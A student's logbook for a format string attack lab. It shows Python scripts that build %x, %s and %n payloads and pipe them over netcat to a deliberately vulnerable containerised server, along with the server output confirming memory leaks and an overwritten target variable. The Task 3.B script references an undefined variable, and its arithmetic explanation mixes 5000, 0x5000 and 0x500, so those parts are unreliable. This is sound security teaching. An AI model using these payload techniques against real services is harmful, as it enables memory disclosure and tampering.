# Loogbook 6 - Format String Attack Lab

## Setup Lab

### Turning off Countermeasure

```bash
[10/22/25]seed@VM:~/.../Format_String$ sudo sysctl -w kernel.randomize_va_space=0
kernel.randomize_va_space = 0
```

### The Vulnerable Program

```bash
[10/22/25]seed@VM:~/.../server-code$ make
gcc -o server server.c
gcc -DBUF_SIZE=100 -z execstack  -static -m32 -o format-32 format.c
format.c: In function ‘myprintf’:
format.c:44:5: warning: format not a string literal and no format arguments [-Wformat-security]
   44 |     printf(msg);
      |     ^~~~~~
gcc -DBUF_SIZE=100 -z execstack  -o format-64 format.c
format.c: In function ‘myprintf’:
format.c:44:5: warning: format not a string literal and no format arguments [-Wformat-security]
   44 |     printf(msg);
      |     ^~~~~~
[10/22/25]seed@VM:~/.../server-code$ make install
cp server ../fmt-containers
cp format-* ../fmt-containers
```

### Container Setup and Commands

```bash
[10/22/25]seed@VM:~/.../server-code$ dcup
Creating network "net-10.9.0.0" with the default driver
Creating server-10.9.0.5 ... done
Creating server-10.9.0.6 ... done
Attaching to server-10.9.0.5, server-10.9.0.6
```

```bash
[10/22/25]seed@VM:~/.../server-code$ dockps
d67babad8bf6  server-10.9.0.6
69d79817c1ee  server-10.9.0.5
[10/22/25]seed@VM:~/.../server-code$ docksh 69
root@69d79817c1ee:/fmt# whoami
root
```

## Task 1 - Crashing the Program

In this task we interact with the vulnerable server inside the server containers. One container runs a 32-bit vulnerable program (10.9.0.5) which accepts up to 1500 bytes of input and prints it using a format function that is not safe. We use this environment to experiment with format-string payloads.

First, we send a simple message (for example, "hello") to observe the server's behavior and the diagnostic output it prints: buffer addresses, the secret message address, the target variable address, and the value of the target variable before and after printing.

The actual task is to create an input that causes the process running the vulnerable function to crash when it tries to print our payload. To build long or precise payloads we generate them with a small script (for example, the provided build_string.py) and send them with netcat using `cat <file> | nc 10.9.0.5 9090`.

Common format string parameters used in this lab:

| Parameters | Output                                                                  |
| ---------- | ----------------------------------------------------------------------- |
| `%x`       | Reads a value from the stack.                                           |
| `%s`       | Reads a string from the process's memory.                               |
| `%n`       | Writes the number of characters printed so far to an address in memory. |

### Test

Client side:

```bash
[10/22/25]seed@VM:~/.../server-code$ echo hello | nc 10.9.0.5 9090
^C
```

Server side:

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffffd380
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 6 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffffd2a8
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 | hello
server-10.9.0.5 | The target variable's value (after):  0x11223344
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

### Bad File

Client side:

```bash
[10/22/25]seed@VM:~/.../attack-code$ python3 build_string.py
[10/22/25]seed@VM:~/.../attack-code$ ls
badfile  build_string.py  exploit.py
[10/22/25]seed@VM:~/.../attack-code$ cat badfile | nc 10.9.0.5 9090
```

Server side:

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffffd380
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 1500 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffffd2a8
server-10.9.0.5 | The target variable's value (before): 0x11223344
```

## Task 2 - Printing Out the Server Program's Memory

### Task 2.A - Stack Data

Client side:

```bash
[11/05/25]seed@VM:~/.../attack-code$ vim build_string.py
[11/05/25]seed@VM:~/.../attack-code$ python3 build_string.py
[11/05/25]seed@VM:~/.../attack-code$ cat badfile | nc 10.9.0.5 9090
```

`build_string.py`:

```py
import sys
N = 1500
content = bytearray(0x0 for i in range(N))

number  = 0xbfffeeee
content[0:4]  =  (number).to_bytes(4,byteorder='little')
s = "%.8x."*180 + "%n"
fmt  = (s).encode('latin-1')
content[4:4+len(fmt)] = fmt

with open('badfile', 'wb') as f:
  f.write(content)
```

Server Output:

```bash
server-10.9.0.5 | ����11223344.00001000.08049db5.080e5320.080e61c0.ffb5efb0.ffb5eed8.080e62d4.080e5000.ffb5ef78.08049f7e.ffb5efb0.00000000.00000064.08049f47.080e5320.000005dc.000005dc.ffb5efb0.ffb5efb0.09d27720.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.15a39600.080e5000.080e5000.ffb5f598.08049eff.ffb5efb0.000005dc.000005dc.080e5320.00000000.00000000.00000000.ffb5f664.00000000.00000000.00000000.000005dc.bfffeeee.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e78382e.78382e25.382e252e.2e252e78.252e7838.2e7Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffb616d0
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 1500 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffb615f8
server-10.9.0.5 | The target variable's value (before): 0x11223344
```

We can see the first 4 bytes (`0xbfffeeee`) in the output of the server. It is also worth mentioning that the string is in the position 64. This will be very useful in the task 3.A.

The main vulnerability of the server program is that it accepts a format string as an argument without sanitization. The attacker can take advantage of this by writing pass the memory boundaries of the stack with a "`%.8x`" string. This makes the server code susceptible to format string attacks, which can lead to severe consequences such as memory leaks.

This attack is not limited to cases where the string is allocated on the stack. Format string vulnerabilities occur because user-controlled input is interpreted as a format string by functions like `printf`, regardless of whether the string resides in the stack or the heap. Specifiers such as "`%.8x`" can read arbitrary memory locations, and `%n` can write to them. However, exploiting the vulnerability is often easier when the string is on the stack, since the stack contains function arguments, local variables, and return addresses that are more predictable and accessible. When the string is allocated on the heap, the attack remains possible, but targeting specific memory locations may be more difficult because of the heap's less predictable structure and distance from critical control data.

### Task 2.B - Heap Data

When running the server, we can see the address of the secret message (`0x080b4008`):

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffffd5c0
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
```

`build_string.py`:

```py
import sys
N = 1500
content = bytearray(0x0 for i in range(N))

number  = 0x080b4008 # the address of the secret message
content[0:4]  =  (number).to_bytes(4,byteorder='little')
s = "%x" + "%s" # here we use the s format string to read from the process's memory
fmt  = (s).encode('latin-1')
content[8:8+len(fmt)] = fmt

with open('badfile', 'wb') as f:
  f.write(content)
```

Client side:

```bash
[11/05/25]seed@VM:~/.../attack-code$ vim build_string.py
[11/05/25]seed@VM:~/.../attack-code$ python3 build_string.py
[11/05/25]seed@VM:~/.../attack-code$ cat badfile | nc 10.9.0.5 9090
```

Server side:

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffffd1f0
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 1500 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffffd118
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 |@
                 The target variable's value (after):  0x11223344
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

Here we can see the secret message ("`@`") being printed by the server.

## Task 3 - Modifying the Server Program’s Memory

### Task 3.A - Change the value to a different value

The number 63 is the exact offset required so that, after processing 63 `%.8x` specifiers (justified in the task 2.A), the next value on the stack corresponds to the address of the target variable we want to modify. This ensures that when the `%n` format specifier is reached, it writes to the correct memory location. The offset is determined by the stack layout and how many values must be skipped for `%n` to reference the intended address.

`build_string.py`:

```py
import sys

address = 0x080e5068
address_in_bytes = (address).to_bytes(4,byteorder='little')

payload = address_in_bytes + b"%.8x."*63 + b"%n"

with open('badfile', 'wb') as f:
  f.write(payload)
```

Client side:

```bash
[11/05/25]seed@VM:~/.../attack-code$ vim build_string.py
[11/05/25]seed@VM:~/.../attack-code$ python3 build_string.py
[11/05/25]seed@VM:~/.../attack-code$ cat badfile | nc 10.9.0.5 9090
^C
```

Server side:

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffd09040
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 321 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffd08f68
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 | h11223344.00001000.08049db5.080e5320.080e61c0.ffd09040.ffd08f68.080e62d4.080e5000.ffd09008.08049f7e.ffd09040.00000000.00000064.08049f47.080e5320.0000049b.ffd09181.ffd09040.080e5320.09db6720.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.00000000.51e4ff00.080e5000.080e5000.ffd09628.08049eff.ffd09040.00000141.000005dc.080e5320.00000000.00000000.00000000.ffd096f4.00000000.00000000.00000000.00000141.The target variable's value (after):  0x0000023b
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

The output line `"The target variable's value (after):  0x0000023b"` confirms that the attack was successful, as the value of the target variable was modified.

### Task 3.B - Change the value to 0x5000

`build_string.py`:

```py
import sys

address  = 0x080e5068
content[0:4]  =  (address).to_bytes(4,byteorder='little')
n=0x5000-62*8-4

s = "%.8x"*62 +f"%.{n}x"+ "%n"

# The line shows how to store the string s at offset 8
fmt  = (s).encode('latin-1')
content[4:4+len(fmt)] = fmt

with open('badfile', 'wb') as f:
  f.write(content)
```

Client side:

```bash
[11/05/25]seed@VM:~/.../attack-code$ vim build_string.py
[11/05/25]seed@VM:~/.../attack-code$ python3 build_string.py
[11/05/25]seed@VM:~/.../attack-code$ cat badfile | nc 10.9.0.5 9090
^C
```

Server side:

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffc0a5e0
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 1500 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffc0a508
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 | h112233440000100008049db5080e5320080e61c0ffc0a5e0ffc0a508080e62d4080e5000ffc0a5a808049f7effc0a5e0000000000000006408049f47080e5320000005dc000005dcffc0a5e0ffc0a5e008ff772000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000ac73f300080e5000080e5000ffc0abc808049effffc0a5e0000005dc000005dc080e5320000000000000000000000000ffc0ac940000...00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000005dcThe target variable's value (after):  0x00005000
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

We used `n = 5000 - 62*8 - 4`, because we know `%n` will write the value of printed chars which we want that be (`0x5000`).

- `"%.8x"*62"` -> Will print 8 chars and advance 4 bytes in the stack memory 62 times.
- `"%.{n}x"` -> Will print the remaining value of chars need to get 5000 and advance another memory space in the stack memory.
- `"%n"`-> Will write to the address the value of printed chars (0x500). Wielding the expected change to the target variable.

Note: We also subtract 4 since the target variable's address occupies 4 bytes.
